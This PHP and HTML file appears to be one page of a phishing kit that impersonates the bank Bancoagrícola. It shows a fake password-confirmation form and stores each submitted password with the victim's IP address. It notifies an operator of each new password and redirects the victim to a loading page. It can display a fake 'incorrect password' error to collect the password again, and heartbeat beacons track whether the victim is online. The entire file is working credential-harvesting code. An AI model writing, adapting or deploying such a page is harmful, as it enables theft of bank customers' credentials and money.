<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En validación de clave',
        'destino' => 'clave',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$mensajeErrorClave = 'La clave ingresada es incorrecta. Verifícala e inténtalo nuevamente.';
$errorClave = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || (($s['destino'] ?? '') === 'clave_err')
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $claveNueva = trim((string)($_POST['clave'] ?? ''));
    if ($claveNueva === '') {
        $errorClave = true;
        guardarSesiones($sesiones);
    } else {
        $s['clave'] = $claveNueva;
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '🔑 Clave enviada por el usuario',
            'Nueva clave recibida',
            'carga'
        );

        header('Location: carga.php?sid=' . urlencode($sid));
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'clave.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Clave — Bancoagrícola</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <link href="https://fonts.googleapis.com/css2?family=Mulish:wght@600;700&amp;family=Instrument+Sans:wght@400;500;600;700&amp;family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>.material-symbols-outlined { display: inline-block; width: 1em; height: 1em; line-height: 1 !important; box-sizing: content-box; overflow: hidden; white-space: nowrap; direction: ltr; vertical-align: middle; }</style>
</head>
<body class="bg-white sm:bg-[#F7F7F7] text-[#2C2A29] antialiased" style="font-family: 'Instrument Sans', sans-serif;">
  <main class="min-h-screen w-full flex flex-col sm:items-center sm:justify-center sm:p-6">
    <div class="w-full min-h-screen sm:min-h-[640px] sm:max-w-[440px] bg-white sm:rounded-2xl sm:shadow-md flex flex-col justify-between overflow-hidden">
      <div class="flex flex-col">
        <header class="w-full px-6 pt-6 pb-3 flex items-center justify-center">
          <span class="text-[22px] font-bold tracking-tight" style="font-family: 'Mulish', sans-serif;">Bancoagrícola</span>
        </header>

        <div class="px-6 pt-2 pb-4 text-center">
          <h1 class="text-[18px] font-bold" style="font-family: 'Mulish', sans-serif;">Confirmación de clave</h1>
          <p class="text-[14px] text-[#595959] mt-1">Ingresa tu clave para continuar.</p>
        </div>

        <div role="alert" class="<?php echo $errorClave ? 'flex' : 'hidden'; ?> w-full bg-[#EEF4F7] border-y border-[#DCE6EC] items-stretch">
          <div class="w-12 shrink-0 bg-[#52A9E8] flex items-center justify-center text-white">
            <span class="material-symbols-outlined text-[22px]" aria-hidden="true">lightbulb</span>
          </div>
          <div class="flex-1 px-3.5 py-3 flex items-center">
            <p class="text-[13.5px] leading-[18px] text-[#2C2A29]">
              <?php echo htmlspecialchars($mensajeErrorClave, ENT_QUOTES, 'UTF-8'); ?>
            </p>
          </div>
        </div>
      </div>

      <form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" class="w-full px-6 py-6 flex flex-col gap-5">
        <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">

        <label class="flex flex-col w-full gap-1.5">
          <span class="text-[14px] text-[#595959]">Clave</span>
          <input type="password" name="clave" required class="w-full bg-transparent border-0 border-b border-[#767676] px-0 py-2 text-[15px] text-[#2C2A29] focus:ring-0 focus:border-b-2 focus:border-[#2C2A29]">
        </label>

        <div class="pt-4">
          <button type="submit" class="w-full rounded-full bg-[#FDDA24] hover:bg-[#E6C500] text-[#221B00] py-3.5 px-6 text-[15px] font-bold uppercase tracking-wide cursor-pointer">
            CONTINUAR
          </button>
        </div>
      </form>
    </div>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body>
</html>